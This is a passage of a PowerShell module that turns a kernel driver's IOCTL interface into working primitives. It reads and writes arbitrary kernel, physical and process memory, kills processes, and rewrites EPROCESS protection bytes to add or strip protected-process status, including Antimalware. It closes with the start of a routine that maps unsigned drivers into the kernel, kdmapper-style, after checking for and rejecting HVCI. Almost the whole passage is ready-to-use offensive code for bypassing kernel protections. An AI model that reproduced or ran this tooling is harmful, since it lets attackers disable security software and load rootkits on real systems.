            PTE             = [Marshal]::ReadInt64($inOutPtr, 56)
            PageSize        = $pageLabel
            PhysicalAddress = [Marshal]::ReadInt64($inOutPtr, 64)
            FailedLevel     = $failedLabel
            Status          = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_CPUID (0x817 -> 0x22205C) | Size: 24 bytes
function Invoke-Cpuid {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$FunctionId,
        [Int32]$SubFunctionId = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24
    try {
        [Marshal]::WriteInt32($inOutPtr, 0, $FunctionId)
        [Marshal]::WriteInt32($inOutPtr, 4, $SubFunctionId)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22205C -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24

        [PSCustomObject]@{
            FunctionId    = $FunctionId
            SubFunctionId = $SubFunctionId
            EAX           = [Int32][Marshal]::ReadInt32($inOutPtr, 8)
            EBX           = [Int32][Marshal]::ReadInt32($inOutPtr, 12)
            ECX           = [Int32][Marshal]::ReadInt32($inOutPtr, 16)
            EDX           = [Int32][Marshal]::ReadInt32($inOutPtr, 20)
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Process
# IOCTL_READ_PROCESS_MEM (0x806 -> 0x222018)  | Size: 40 bytes
# IOCTL_WRITE_PROCESS_MEM (0x814 -> 0x222050) | Size: 40 bytes
function Read-ProcessMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$TargetAddress,
        [Int64]$Size = 64,
        [switch]$HexView
    )
    Assert-KernelHandle $Handle

    $localRecvBuf = Set-IntPtr -Size $Size
    $inOutPtr     = Set-IntPtr -Size 40 -TypeSize ([Int32], [Int32], [Int64], [Int64], [Int64], [Int64]) -Values (
        $ProcessId,
        0,
        $TargetAddress,
        [Int64]$localRecvBuf.ToInt64(),
        $Size,
        0
    )
    try {
        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222018 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesRead = [Int64][Marshal]::ReadInt64($inOutPtr, 32)
        $copied    = @()

        if ($bytesRead -gt 0) {
            $len = [Int32][Math]::Min($bytesRead, $Size)
            $copied = New-Object Byte[] $len
            [Marshal]::Copy($localRecvBuf, $copied, 0, $len)
            if ($HexView) {
                Format-HexView -Address $localRecvBuf -Size $len -Mode 16x
            }
        }

        [PSCustomObject]@{
            ProcessId     = $ProcessId
            TargetAddress = $TargetAddress
            BytesRead     = $bytesRead
            Bytes         = $copied
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $localRecvBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Write-ProcessMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Parameter(Mandatory)][Int64]$TargetAddress,
        [Parameter(Mandatory)][Byte[]]$Bytes
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $srcBuf   = Set-IntPtr -Size $Bytes.Length
    $inOutPtr = Set-IntPtr -Size 40 -TypeSize ([Int32], [Int32], [Int64], [Int64], [Int64], [Int64]) -Values (
        $ProcessId,
        0,
        $TargetAddress,
        [Int64]$srcBuf.ToInt64(),
        [Int64]$Bytes.Length,
        0
    )
    try {
        [Marshal]::Copy($Bytes, 0, $srcBuf, $Bytes.Length)
        $status       = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222050 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesWritten = [Int64][Marshal]::ReadInt64($inOutPtr, 32)

        [PSCustomObject]@{
            ProcessId    = $ProcessId
            TargetAddress = $TargetAddress
            BytesWritten = $bytesWritten
            Status       = $status
        }
    }
    finally {
        Release-IntPtr $srcBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_TERMINATE_PROCESS (0x805 -> 0x222014) | Size: 8 bytes
function Stop-TargetProcess {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [Int32]$ExitStatus = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 8 -TypeSize ([Int32], [Int32]) -Values ($ProcessId, $ExitStatus)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222014 -InOutPtr $inOutPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            ProcessId  = $ProcessId
            ExitStatus = $ExitStatus
            Status     = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_GET_EPROCESS (0x80E -> 0x222038) | Size: 16 bytes
function Get-ProcessEprocess {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($ProcessId, 0, 0)
    try {
        $status   = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222038 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 16
        $eprocess = [Int64][Marshal]::ReadInt64($inOutPtr, 8)

        [PSCustomObject]@{
            ProcessId       = $ProcessId
            EprocessAddress = $eprocess
            Status          = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

$script:PsProtectionOffset = 0
function Find-PsProtectionOffset {
    $build = [int](Get-CimInstance Win32_OperatingSystem).BuildNumber
    $script:PsProtectionOffset = switch ($true) {
        ($build -ge 26100) { 0x5FA; break }
        ($build -ge 19041) { 0x87A; break }
        ($build -ge 18362) { 0x6FA; break }
        ($build -ge 17134) { 0x6CA; break }
        ($build -ge 14393) { 0x6C2; break }
        ($build -ge 10240) { 0x6AA; break }
        default            { 0x87A }
    }
}
function Get-ProcessProtection {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId
    )
    Assert-KernelHandle $Handle

    if ($script:PsProtectionOffset -eq 0) { Find-PsProtectionOffset }

    $eproc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId
    if (-not $eproc.Status.Success) { throw "Failed to get EPROCESS for PID $ProcessId : 0x$($eproc.Status.NTSTATUS)" }

    $protAddr = [Int64]$eproc.EprocessAddress + $script:PsProtectionOffset

    $readResult = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $protAddr -Size 1
    if (-not $readResult.Status.Success) { throw "Failed to read PS_PROTECTION: 0x$($readResult.Status.NTSTATUS)" }

    $protByte = 0
    try { $protByte = [Marshal]::ReadByte([IntPtr]$readResult.AllocatedUserPtr) }
    finally { Release-IntPtr ([IntPtr]$readResult.AllocatedUserPtr) -Method NtHandle }

    $signerInt = ($protByte -shr 4) -band 0x0F
    $typeInt   = $protByte -band 0x0F

    $signerNames = @('None','Authenticode','CodeGen','Antimalware','Lsa','Windows','WinTcb','WinSystem','App')
    $typeNames   = @('None','PPL','PP')

    [PSCustomObject]@{
        ProcessId        = $ProcessId
        EprocessAddress  = '0x{0:X16}' -f ([Int64]$eproc.EprocessAddress)
        ProtectionOffset = '0x{0:X}' -f $script:PsProtectionOffset
        ProtectionByte   = '0x{0:X2}' -f $protByte
        Signer           = if ($signerInt -lt $signerNames.Count) { $signerNames[$signerInt] } else { "Unknown ($signerInt)" }
        Type             = if ($typeInt -lt $typeNames.Count) { $typeNames[$typeInt] } else { "Unknown ($typeInt)" }
        SignerValue      = $signerInt
        TypeValue        = $typeInt
    }
}

function Set-ProcessProtection {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$ProcessId,
        [ValidateSet('None','Authenticode','CodeGen','Antimalware','Lsa','Windows','WinTcb','WinSystem','App')]
        [string]$Signer = 'None',
        [ValidateSet('None','PPL','PP')]
        [string]$Type = 'None'
    )
    Assert-KernelHandle $Handle
    if ($ProcessId -le 4) { throw "Cannot modify System/Idle process protection." }

    if ($script:PsProtectionOffset -eq 0) { Find-PsProtectionOffset }

    $signerInt = switch ($Signer) {
        'Authenticode' { 1 } 'CodeGen' { 2 } 'Antimalware' { 3 }
        'Lsa' { 4 } 'Windows' { 5 } 'WinTcb' { 6 }
        'WinSystem' { 7 } 'App' { 8 } default { 0 }
    }
    $typeInt = switch ($Type) { 'PPL' { 1 } 'PP' { 2 } default { 0 } }

    $eproc = Get-ProcessEprocess -Handle $Handle -ProcessId $ProcessId
    if (-not $eproc.Status.Success) { throw "Failed to get EPROCESS for PID $ProcessId : 0x$($eproc.Status.NTSTATUS)" }

    $protAddr = [Int64]$eproc.EprocessAddress + $script:PsProtectionOffset

    $readResult = Read-KernelVaToUserAlloc -Handle $Handle -TargetVA $protAddr -Size 1
    if (-not $readResult.Status.Success) { throw "Failed to read PS_PROTECTION: 0x$($readResult.Status.NTSTATUS)" }

    $origByte = 0
    try { $origByte = [Marshal]::ReadByte([IntPtr]$readResult.AllocatedUserPtr) }
    finally { Release-IntPtr ([IntPtr]$readResult.AllocatedUserPtr) -Method NtHandle }

    $newByte = [byte](($signerInt -shl 4) -bor $typeInt)

    Write-Host ("Setting protection for PID {0} at 0x{1:X16} : 0x{2:X2} -> 0x{3:X2}" -f `
        $ProcessId, ([Int64]$protAddr), $origByte, $newByte) -ForegroundColor Cyan

    $writeResult = Write-KernelVaMemory -Handle $Handle -TargetVA $protAddr -Bytes @($newByte)

    if ($writeResult.Status.Success) {
        Write-Host "Protection updated successfully." -ForegroundColor Green
    } else {
        Write-Host "Write failed: 0x$($writeResult.Status.NTSTATUS)" -ForegroundColor Red
    }

    [PSCustomObject]@{
        ProcessId        = $ProcessId
        EprocessAddress  = '0x{0:X16}' -f ([Int64]$eproc.EprocessAddress)
        ProtectionOffset = '0x{0:X}' -f $script:PsProtectionOffset
        OriginalByte     = '0x{0:X2}' -f $origByte
        NewByte          = '0x{0:X2}' -f $newByte
        Signer           = $Signer
        Type             = $Type
        Status           = $writeResult.Status.Success
    }
}
#endregion
#region Port & MSR
# IOCTL_PORT_READ (0x807 -> 0x22201C) | Size: 8 bytes
function Read-IoPort {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int16]$Port,
        [ValidateSet(1, 2, 4)][Byte]$Width = 1
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 8 -TypeSize ([Int16], [Byte], [Byte], [Int32]) -Values ($Port, $Width, 0, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22201C -InOutPtr $inOutPtr -InputSize 8 -OutputSize 8
        $val    = [Int32][Marshal]::ReadInt32($inOutPtr, 4)

        [PSCustomObject]@{
            Port   = $Port
            Width  = $Width
            Value  = $val
            Status = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_PORT_WRITE (0x808 -> 0x222020) | Size: 8 bytes
function Write-IoPort {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int16]$Port,
        [Parameter(Mandatory)][Int32]$Value,
        [ValidateSet(1, 2, 4)][Byte]$Width = 1
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 8 -TypeSize ([Int16], [Byte], [Byte], [Int32]) -Values ($Port, $Width, 0, $Value)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222020 -InOutPtr $inOutPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            Port   = $Port
            Width  = $Width
            Value  = $Value
            Status = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_MSR_READ (0x80A -> 0x222028) | Size: 16 bytes
function Read-CpuMsr {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$MsrIndex,
        [Int32]$CoreIndex = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($MsrIndex, $CoreIndex, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222028 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 16
        $val    = [Int64][Marshal]::ReadInt64($inOutPtr, 8)

        [PSCustomObject]@{
            MsrIndex  = $MsrIndex
            CoreIndex = $CoreIndex
            Value     = $val
            Status    = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_MSR_WRITE (0x80B -> 0x22202C) | Size: 16 bytes
function Write-CpuMsr {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int32]$MsrIndex,
        [Parameter(Mandatory)][Int64]$Value,
        [Int32]$CoreIndex = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int32], [Int32], [Int64]) -Values ($MsrIndex, $CoreIndex, $Value)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22202C -InOutPtr $inOutPtr -InputSize 16 -OutputSize 0
        [PSCustomObject]@{
            MsrIndex  = $MsrIndex
            CoreIndex = $CoreIndex
            Value     = $Value
            Status    = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Map & Alloc
# IOCTL_MAP_PHYSICAL_MEM (0x803 -> 0x22200C) | Size: 24 bytes
# IOCTL_UNMAP_PHYSICAL_MEM (0x804 -> 0x222010) | Size: 8 bytes
function Map-PhysicalMemoryView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Int64]$Size = 64
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values ($PhysicalAddress, $Size, 0)
    try {
        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22200C -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $mappedPtr = [Marshal]::ReadIntPtr($inOutPtr, 16)

        [PSCustomObject]@{
            PhysicalAddress   = $PhysicalAddress
            Size              = $Size
            MappedUserAddress = $mappedPtr
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Unmap-PhysicalMemoryView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][IntPtr]$MappedUserAddress
    )
    Assert-KernelHandle $Handle

    $unmapPtr = Set-IntPtr -Size 8 -TypeSize ([Int64]) -Values ([Int64]$MappedUserAddress.ToInt64())
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222010 -InOutPtr $unmapPtr -InputSize 8 -OutputSize 0
        [PSCustomObject]@{
            MappedUserAddress = $MappedUserAddress
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $unmapPtr -Method Auto
    }
}

# IOCTL_MAP_IO_SPACE (0x810 -> 0x222040) | Size: 48 bytes
# IOCTL_UNMAP_IO_SPACE (0x811 -> 0x222044) | Size: 16 bytes
function Map-IoSpaceView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Int64]$Size = 4096,
        [ValidateSet('NonCached', 'Cached', 'WriteCombined')][string]$CacheType = 'NonCached',
        [IntPtr]$PreviousUserAddress = [IntPtr]::Zero,
        [Int64]$PreviousSize = 0
    )
    Assert-KernelHandle $Handle

    $cacheId = switch ($CacheType) {
        'NonCached'     { 0 }
        'Cached'        { 1 }
        'WriteCombined' { 2 }
    }

    $inOutPtr = Set-IntPtr -Size 48
    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $PhysicalAddress)
        [Marshal]::WriteInt64($inOutPtr, 8,  $Size)
        [Marshal]::WriteInt32($inOutPtr, 16, $cacheId)
        [Marshal]::WriteInt32($inOutPtr, 20, 0)
        [Marshal]::WriteInt64($inOutPtr, 24, [Int64]$PreviousUserAddress.ToInt64())
        [Marshal]::WriteInt64($inOutPtr, 32, $PreviousSize)
        [Marshal]::WriteInt64($inOutPtr, 40, 0)

        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222040 -InOutPtr $inOutPtr -InputSize 48 -OutputSize 48
        $mappedPtr = [Marshal]::ReadIntPtr($inOutPtr, 40)

        [PSCustomObject]@{
            PhysicalAddress   = $PhysicalAddress
            Size              = $Size
            CacheType         = $CacheType
            MappedUserAddress = $mappedPtr
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Unmap-IoSpaceView {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][IntPtr]$MappedUserAddress,
        [Int64]$Size = 0
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 16 -TypeSize ([Int64], [Int64]) -Values ([Int64]$MappedUserAddress.ToInt64(), $Size)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222044 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 0
        [PSCustomObject]@{
            MappedUserAddress = $MappedUserAddress
            Status            = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_ALLOC_POOL (0x818 -> 0x222060) | Size: 24 bytes
# IOCTL_FREE_POOL (0x819 -> 0x222064) | Size: 16 bytes
function New-KernelPoolAlloc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$Size,
        [string]$PoolTag = 'hlpK'
    )
    Assert-KernelHandle $Handle

    # Convert 4-char tag to ULONG (little-endian)
    $tagBytes = [System.Text.Encoding]::ASCII.GetBytes($PoolTag.PadRight(4).Substring(0,4))
    $tagVal   = [BitConverter]::ToInt32($tagBytes, 0)

    $inOutPtr = Set-IntPtr -Size 24
    try {
        [Marshal]::WriteInt64($inOutPtr, 0, [Int64]$Size)         # Size (offset 0)
        [Marshal]::WriteInt32($inOutPtr, 8, [Int32]$tagVal)       # PoolTag (offset 8)
        # Reserved at offset 12 = 0
        # KernelAddress output at offset 16

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222060 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24

        $kernelAddr = [Marshal]::ReadInt64($inOutPtr, 16)

        [PSCustomObject]@{
            Size          = $Size
            PoolTag       = $PoolTag
            KernelAddress = $kernelAddr
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
function Free-KernelPoolAlloc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$KernelAddress,
        [string]$PoolTag = 'hlpK'
    )
    Assert-KernelHandle $Handle

    $tagBytes = [System.Text.Encoding]::ASCII.GetBytes($PoolTag.PadRight(4).Substring(0,4))
    $tagVal   = [BitConverter]::ToInt32($tagBytes, 0)

    $inOutPtr = Set-IntPtr -Size 16
    try {
        [Marshal]::WriteInt64($inOutPtr, 0, $KernelAddress)       # KernelAddress (offset 0)
        [Marshal]::WriteInt32($inOutPtr, 8, [Int32]$tagVal)       # PoolTag (offset 8)

        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222064 -InOutPtr $inOutPtr -InputSize 16 -OutputSize 0

        [PSCustomObject]@{
            KernelAddress = $KernelAddress
            PoolTag       = $PoolTag
            Status        = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Read & Write
# IOCTL_READ_AND_ALLOC_VA (0x801 -> 0x222004) | Size: 24 bytes
function Read-KernelVaToUserAlloc {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$TargetVA,
        [Int64]$Size = 64,
        [switch]$HexView,
        [switch]$AutoFree
    )
    Assert-KernelHandle $Handle

    $inOutPtr = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values ($TargetVA, $Size, 0)
    try {
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222004 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 24
        $allocPtr = [Marshal]::ReadIntPtr($inOutPtr, 16)

        if ($allocPtr -ne [IntPtr]::Zero -and $HexView) {
            Format-HexView -Address $allocPtr -Size $Size -Mode 16x
        }
        if ($allocPtr -ne [IntPtr]::Zero -and $AutoFree) {
            Release-IntPtr $allocPtr -Method Auto
            $allocPtr = [IntPtr]::Zero
        }

        [PSCustomObject]@{
            TargetVA         = $TargetVA
            Size             = $Size
            AllocatedUserPtr = $allocPtr
            Status           = $status
        }
    }
    finally {
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WRITE_KERNEL_VA (0x802 -> 0x222008) | Size: 24 bytes
function Write-KernelVaMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$TargetVA,
        [Parameter(Mandatory)][Byte[]]$Bytes
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $srcBufPtr = Set-IntPtr -Size $Bytes.Length
    $inOutPtr  = Set-IntPtr -Size 24 -TypeSize ([Int64], [Int64], [Int64]) -Values (
        $TargetVA,
        [Int64]$srcBufPtr.ToInt64(),
        [Int64]$Bytes.Length
    )
    try {
        [Marshal]::Copy($Bytes, 0, $srcBufPtr, $Bytes.Length)
        $status = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222008 -InOutPtr $inOutPtr -InputSize 24 -OutputSize 0

        [PSCustomObject]@{
            TargetVA     = $TargetVA
            BytesWritten = $Bytes.Length
            Status       = $status
        }
    }
    finally {
        Release-IntPtr $srcBufPtr -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_READ_PHYSICAL_MEM (0x812 -> 0x222048) | Size: 40 bytes
function Read-PhysicalMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Int64]$Offset = 0,
        [Int64]$Size = 64,
        [ValidateSet('NonCached', 'Cached', 'WriteCombined')][string]$CacheType = 'NonCached',
        [bool]$UseMmCopyMemory = $true,
        [switch]$HexView
    )
    Assert-KernelHandle $Handle
    if ($Size -le 0) { throw "Size must be greater than 0." }
    if ($PhysicalAddress -lt 0) { throw "PhysicalAddress cannot be negative." }
    if ($Offset -lt 0) { throw "Offset cannot be negative." }

    $effectivePA = $PhysicalAddress + $Offset

    $cacheId = switch ($CacheType) {
        'NonCached'     { 0 }
        'Cached'        { 1 }
        'WriteCombined' { 2 }
    }

    $recvBuf  = Set-IntPtr -Size $Size
    $inOutPtr = Set-IntPtr -Size 40
    try {
        [Marshal]::WriteInt64($inOutPtr, 0,  $effectivePA)
        [Marshal]::WriteInt64($inOutPtr, 8,  [Int64]$recvBuf.ToInt64())
        [Marshal]::WriteInt64($inOutPtr, 16, $Size)
        [Marshal]::WriteInt32($inOutPtr, 24, $cacheId)
        [Marshal]::WriteInt32($inOutPtr, 28, $(if ($UseMmCopyMemory) { 1 } else { 0 }))
        [Marshal]::WriteInt64($inOutPtr, 32, 0)

        $status    = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x222048 -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesRead = [Int64][Marshal]::ReadInt64($inOutPtr, 32)
        $copied    = @()

        if ($bytesRead -gt 0) {
            $len = [Int32][Math]::Min($bytesRead, $Size)
            $copied = New-Object Byte[] $len
            [Marshal]::Copy($recvBuf, $copied, 0, $len)
            if ($HexView) {
                Format-HexView -Address $recvBuf -Size $len -Mode 16x
            }
        }

        [PSCustomObject]@{
            PhysicalAddress  = $PhysicalAddress
            Offset           = $Offset
            EffectivePA      = $effectivePA
            BytesTransferred = $bytesRead
            Bytes            = $copied
            Status           = $status
        }
    }
    finally {
        Release-IntPtr $recvBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}

# IOCTL_WRITE_PHYSICAL_MEM (0x813 -> 0x22204C) | Size: 40 bytes
function Write-PhysicalMemory {
    param(
        [Parameter(Mandatory)][IntPtr]$Handle,
        [Parameter(Mandatory)][Int64]$PhysicalAddress,
        [Parameter(Mandatory)][Byte[]]$Bytes,
        [ValidateSet('NonCached', 'Cached', 'WriteCombined')][string]$CacheType = 'NonCached'
    )
    Assert-KernelHandle $Handle
    if ($Bytes.Length -eq 0) { throw "Bytes array cannot be empty." }

    $cacheId = switch ($CacheType) {
        'NonCached'     { 0 }
        'Cached'        { 1 }
        'WriteCombined' { 2 }
    }

    $srcBuf   = Set-IntPtr -Size $Bytes.Length
    $inOutPtr = Set-IntPtr -Size 40
    try {
        [Marshal]::Copy($Bytes, 0, $srcBuf, $Bytes.Length)

        [Marshal]::WriteInt64($inOutPtr, 0,  $PhysicalAddress)
        [Marshal]::WriteInt64($inOutPtr, 8,  [Int64]$srcBuf.ToInt64())
        [Marshal]::WriteInt64($inOutPtr, 16, [Int64]$Bytes.Length)
        [Marshal]::WriteInt32($inOutPtr, 24, $cacheId)
        [Marshal]::WriteInt32($inOutPtr, 28, 0)
        [Marshal]::WriteInt64($inOutPtr, 32, 0)

        $status       = Invoke-DriveCall -Mode 1 -FileHandle $Handle -IoCtrlCode 0x22204C -InOutPtr $inOutPtr -InputSize 40 -OutputSize 40
        $bytesWritten = [Int64][Marshal]::ReadInt64($inOutPtr, 32)

        [PSCustomObject]@{
            PhysicalAddress  = $PhysicalAddress
            BytesTransferred = $bytesWritten
            CacheType        = $CacheType
            Status           = $status
        }
    }
    finally {
        Release-IntPtr $srcBuf -Method Auto
        Release-IntPtr $inOutPtr -Method Auto
    }
}
#endregion
#region Driver
function Map-Driver {
<#
.SYNOPSIS
    Maps an unsigned driver into kernel via PPLcontrol primitives (V3 method).
    based on origional idea from kdmapper.cpp & use modern logic 
    Like, ssdt hooking, etc

.DESCRIPTION
    Optimized for minimal kernel round-trips with full crash logging.

    PHASE 1  Parse PE + build mapped image locally       (0 kernel calls)
    PHASE 2  ExAllocatePoolWithTag                       (1 SSDT)
    PHASE 3  Apply relocations on local buffer           (0 kernel calls)
    PHASE 4  Resolve imports + patch IAT locally         (N SSDT, 1 per import)
    PHASE 5  Write image to kernel in 4K pages           (ceil(ImageSize/4K) Writes)
    PHASE 6  Create DRIVER_OBJECT + init as byte[]       (3 SSDT + 1 Read + 1 Write)
    PHASE 7  Call DriverEntry                            (1 SSDT)

    Total:   7 + N + ceil(ImageSize/0x1000) kernel calls

    Logs every step to screen (Write-Host) and to a file on the Desktop.
    If anything crashes/throws, the log shows exactly which phase and
    what values were in play at the time.

.PARAMETER DriverPath
    Path to the .sys file to map.

.PARAMETER LogPath
    Log file path. Default: Desktop\MapDriver.log
#>
    [CmdletBinding()]
    param (
        [Parameter(Mandatory = $true)]
        [IntPtr]$handle,

        [Parameter(Mandatory = $true)]
        [string]$DriverPath,

        [string]$DriverName   = "MappedDriver",
        [string]$RegistryPath = "\Registry\Machine\System\CurrentControlSet\Services\Fake",

        [string]$DeviceName,                # e.g. "AdvCare opens handle after mapping
        [string]$DevicePrefix = '??',       # namespace prefix: '??' (default) or 'Device'

        [int]$ChunkSize = 0x400,            # shield.sys packet is 0x450, data at 0x50 max 0x400 (1KB)

        [string]$LogPath = (Join-Path ([System.IO.Path]::GetTempPath()) 'MapDriver.log')
    )

function Read-KernelInt64([Int64]$VA) {
    $r = Read-KernelVaToUserAlloc -Handle $handle -TargetVA $VA -Size 8
    try {
        if (-not $r.Status.Success -or $r.AllocatedUserPtr -eq [IntPtr]::Zero) { return 0L }
        return [Int64][Marshal]::ReadInt64($r.AllocatedUserPtr, 0)
    } finally {
        if ($r.AllocatedUserPtr -ne [IntPtr]::Zero) { Release-IntPtr $r.AllocatedUserPtr -Method NtHandle }
    }
}
function Read-KernelInt32([Int64]$VA) {
    $r = Read-KernelVaToUserAlloc -Handle $handle -TargetVA $VA -Size 4
    try {
        if (-not $r.Status.Success -or $r.AllocatedUserPtr -eq [IntPtr]::Zero) { return 0 }
        return [Int32][Marshal]::ReadInt32($r.AllocatedUserPtr, 0)
    } finally {
        if ($r.AllocatedUserPtr -ne [IntPtr]::Zero) { Release-IntPtr $r.AllocatedUserPtr -Method NtHandle }
    }
}

    $ImageBase = Get-KernelModuleInfo -Handle $handle -ModuleName 'ntoskrnl.exe' | select -ExpandProperty ImageBase

    $osBuild = [int](Get-ItemProperty -Path "HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion" -ErrorAction Stop).CurrentBuild
    if ($osBuild -ge 22000) {
        $hypervisorActive = [bool](Get-CimInstance -ClassName Win32_ComputerSystem -ErrorAction Stop).HypervisorPresent
        $dg = Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard -ErrorAction Stop
        $hvciActive = (@($dg.SecurityServicesRunning) -contains 2)
        if ($hypervisorActive -and $hvciActive) {
            throw "Hypervisor / HVCI is active (HypervisorPresent=$hypervisorActive, HVCIActive=$hvciActive). Disable Memory integrity and reboot."
        }
    }

    $Marshal = [Marshal]

    # ================================================================
